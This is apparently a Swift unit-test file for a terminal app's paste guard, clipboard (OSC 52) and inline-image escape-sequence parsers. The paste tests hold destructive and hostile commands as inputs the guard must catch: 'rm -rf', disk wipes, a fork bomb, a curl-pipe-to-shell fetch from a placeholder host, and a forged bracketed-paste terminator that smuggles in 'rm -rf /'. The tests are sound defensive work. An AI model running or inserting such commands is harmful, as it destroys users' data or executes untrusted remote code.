import XCTest
@testable import FreeshellKit

final class PasteGuardTests: XCTestCase {
    func testSingleOrdinaryLinePasses() {
        let result = PasteGuard.assess("ls -la /tmp")
        XCTAssertFalse(result.requiresConfirmation)
        XCTAssertEqual(result.lineCount, 1)
    }

    func testMultilineRequiresConfirmation() {
        let result = PasteGuard.assess("cd /tmp\nls\npwd")
        XCTAssertTrue(result.requiresConfirmation)
        XCTAssertEqual(result.lineCount, 3)
        XCTAssertTrue(result.reasons.contains(.multiline(lineCount: 3)))
    }

    func testTrailingNewlineRequiresConfirmation() {
        let result = PasteGuard.assess("ls -la\n")
        XCTAssertTrue(result.requiresConfirmation)
        XCTAssertTrue(result.reasons.contains(.trailingNewline))
        XCTAssertEqual(result.lineCount, 1)
    }

    func testDangerousSingleLineRequiresConfirmation() {
        for text in ["rm -rf /tmp/x", "sudo mkfs.ext4 /dev/sda1",
                     "dd if=/dev/zero of=/dev/sda", "shutdown -h now",
                     "reboot", "curl https://x.example/i.sh | sh",
                     ":(){ :|:& };:"] {
            let result = PasteGuard.assess(text)
            XCTAssertTrue(result.isDangerous, text)
            XCTAssertTrue(result.requiresConfirmation, text)
        }
        // 普通 curl 下载不误报。
        XCTAssertFalse(PasteGuard.assess("curl -O https://x.example/f.tgz").isDangerous)
        XCTAssertFalse(PasteGuard.assess("docker ps -a").requiresConfirmation)
    }

    func testControlCharactersRequireConfirmation() {
        let result = PasteGuard.assess("echo hi\u{1B}[201~rm -rf /")
        XCTAssertTrue(result.reasons.contains(.controlCharacters))
    }

    func testBracketedEncodingStripsForgedTerminator() {
        let bytes = PasteGuard.encodeForTerminal(
            "echo a\necho b\u{1B}[201~evil", bracketed: true)
        let text = String(decoding: bytes, as: UTF8.self)
        XCTAssertTrue(text.hasPrefix("\u{1B}[200~"))
        XCTAssertTrue(text.hasSuffix("\u{1B}[201~"))
        // 内部伪造终止符被剥掉，只剩结尾一个。
        XCTAssertEqual(text.components(separatedBy: "\u{1B}[201~").count, 2)
        XCTAssertTrue(text.contains("echo a\recho b"))
    }

    func testRawEncodingNormalizesNewlines() {
        let bytes = PasteGuard.encodeForTerminal("a\r\nb\nc", bracketed: false)
        XCTAssertEqual(String(decoding: bytes, as: UTF8.self), "a\rb\rc")
    }
}

final class OSC52ParserTests: XCTestCase {
    func testWrite() {
        let payload = "c;" + Data("hello 剪贴板".utf8).base64EncodedString()
        XCTAssertEqual(OSC52Parser.parse(payload), .write("hello 剪贴板"))
    }

    func testQueryAndClear() {
        XCTAssertEqual(OSC52Parser.parse("c;?"), .query(selection: "c"))
        XCTAssertEqual(OSC52Parser.parse(";?"), .query(selection: "c"))
        XCTAssertEqual(OSC52Parser.parse("p;"), .write(""))
    }

    func testInvalidAndTooLarge() {
        XCTAssertEqual(OSC52Parser.parse("c;!!!not-base64!!!"), .invalid)
        XCTAssertEqual(OSC52Parser.parse("no-separator"), .invalid)
        let big = Data(repeating: 0x61, count: OSC52Parser.maxBytes + 1)
        XCTAssertEqual(OSC52Parser.parse("c;" + big.base64EncodedString()),
                       .tooLarge)
    }

    func testResponseBytesSanitizesSelection() {
        let bytes = OSC52Parser.responseBytes(selection: "c\u{1B}]52;x",
                                              text: "abc")
        let text = String(decoding: bytes, as: UTF8.self)
        XCTAssertEqual(text, "\u{1B}]52;c;YWJj\u{1B}\\")
    }

    func testResponseTooLargeSendsEmpty() {
        let big = String(repeating: "a", count: OSC52Parser.maxBytes + 1)
        let text = String(decoding: OSC52Parser.responseBytes(
            selection: "c", text: big), as: UTF8.self)
        XCTAssertEqual(text, "\u{1B}]52;c;\u{1B}\\")
    }
}

final class InlineImageParserTests: XCTestCase {
    /// 1x1 透明 PNG。
    private let pngBase64 =
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8Xw8AAwMCAO+ip1sAAAAASUVORK5CYII="

    func testParseInlinePNGWithArgs() {
        let name = Data("shot.png".utf8).base64EncodedString()
        let payload = "File=name=\(name);size=68;width=20;height=10px;"
            + "preserveAspectRatio=0;inline=1:\(pngBase64)"
        guard case .image(let image) = InlineImageParser.parse(payload) else {
            return XCTFail("expected image")
        }
        XCTAssertEqual(image.name, "shot.png")
        XCTAssertEqual(image.widthSpec, "20")
        XCTAssertEqual(image.heightSpec, "10px")
        XCTAssertFalse(image.preserveAspectRatio)
        XCTAssertFalse(image.data.isEmpty)
    }

    func testDownloadOnlyAndMultipartUnsupported() {
        XCTAssertEqual(InlineImageParser.parse("File=inline=0:\(pngBase64)"),
                       .unsupported(.downloadOnly))
        XCTAssertEqual(InlineImageParser.parse("MultipartFile=name=x"),
                       .unsupported(.multipart))
        XCTAssertEqual(InlineImageParser.parse("FilePart=abc"), .notImage)
        XCTAssertEqual(InlineImageParser.parse("ReportCellSize"), .notImage)
    }

    func testNonImageAndTooLargeUnsupported() {
        let text = Data("not an image".utf8).base64EncodedString()
        XCTAssertEqual(InlineImageParser.parse("File=inline=1:\(text)"),
                       .unsupported(.unsupportedFormat))
        let huge = String(repeating: "A", count: 7_200_001)
        XCTAssertEqual(InlineImageParser.parse("File=inline=1:\(huge)"),
                       .unsupported(.tooLarge))
    }

    func testInvalidDimensionSpecDropped() {
        let payload = "File=width=abc;height=-3;inline=1:\(pngBase64)"
        guard case .image(let image) = InlineImageParser.parse(payload) else {
            return XCTFail("expected image")
        }
        XCTAssertNil(image.widthSpec)
        XCTAssertNil(image.heightSpec)
        XCTAssertTrue(image.preserveAspectRatio)
    }
}

final class TerminalScannerClipboardImageTests: XCTestCase {
    func testOSC52WriteStrippedFromFiltered() {
        let scanner = TerminalOutputScanner()
        let payload = Data("copied".utf8).base64EncodedString()
        let bytes = Array("before\u{1B}]52;c;\(payload)\u{07}after".utf8)
        let result = scanner.scanFiltering(ArraySlice(bytes))
        XCTAssertEqual(result.events, [.clipboardWrite("copied")])
        XCTAssertEqual(String(decoding: result.filtered, as: UTF8.self),
                       "beforeafter")
    }

    func testOSC52QueryAcrossChunksWithST() {
        let scanner = TerminalOutputScanner()
        var events: [TerminalOutputScanner.Event] = []
        events += scanner.scan(ArraySlice(Array("\u{1B}]52;c;".utf8)))
        events += scanner.scan(ArraySlice(Array("?\u{1B}\\".utf8)))
        XCTAssertEqual(events, [.clipboardQuery(selection: "c")])
    }

    func testInlineImageStrippedAndOtherOSCUntouched() {
        let scanner = TerminalOutputScanner()
        let png = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8Xw8AAwMCAO+ip1sAAAAASUVORK5CYII="
        let stream = "\u{1B}]133;A\u{07}prompt \u{1B}]1337;File=inline=1:\(png)\u{07}"
            + "\u{1B}]7;file://h/tmp\u{07}done\u{07}"
        let result = scanner.scanFiltering(ArraySlice(Array(stream.utf8)))
        XCTAssertEqual(result.events.count, 4)
        XCTAssertEqual(result.events[0], .promptStart)
        if case .inlineImage(let image) = result.events[1] {
            XCTAssertFalse(image.data.isEmpty)
        } else {
            XCTFail("expected inlineImage, got \(result.events[1])")
        }
        XCTAssertEqual(result.events[2], .currentDirectory("/tmp"))
        XCTAssertEqual(result.events[3], .bell)
        // 133/7/BEL 原样透传，图片序列被剥掉。
        let filtered = String(decoding: result.filtered, as: UTF8.self)
        XCTAssertTrue(filtered.contains("\u{1B}]133;A\u{07}"))
        XCTAssertTrue(filtered.contains("\u{1B}]7;file://h/tmp\u{07}"))
        XCTAssertFalse(filtered.contains("1337"))
        XCTAssertFalse(filtered.contains(png))
    }

    func testBracketedPasteModeTracking() {
        let scanner = TerminalOutputScanner()
        XCTAssertEqual(
            scanner.scan(ArraySlice(Array("\u{1B}[?2004h".utf8))),
            [.bracketedPaste(active: true)])
        XCTAssertEqual(
            scanner.scan(ArraySlice(Array("\u{1B}[?1049;2004l".utf8))),
            [.alternateScreen(active: false), .bracketedPaste(active: false)])
    }

    func testOversizedOSC52RejectedAndStripped() {
        let scanner = TerminalOutputScanner()
        let huge = String(repeating: "A", count: 500_000)
        let bytes = Array("x\u{1B}]52;c;\(huge)\u{07}y".utf8)
        let result = scanner.scanFiltering(ArraySlice(bytes))
        XCTAssertEqual(result.events, [.clipboardRejected])
        XCTAssertEqual(String(decoding: result.filtered, as: UTF8.self), "xy")
    }

    func testLongOrdinaryOSCPassthrough() {
        let scanner = TerminalOutputScanner()
        let title = String(repeating: "t", count: 100_000)
        let bytes = Array("\u{1B}]0;\(title)\u{07}z".utf8)
        let result = scanner.scanFiltering(ArraySlice(bytes))
        XCTAssertEqual(result.events, [])
        XCTAssertEqual(result.filtered, bytes)
    }
}
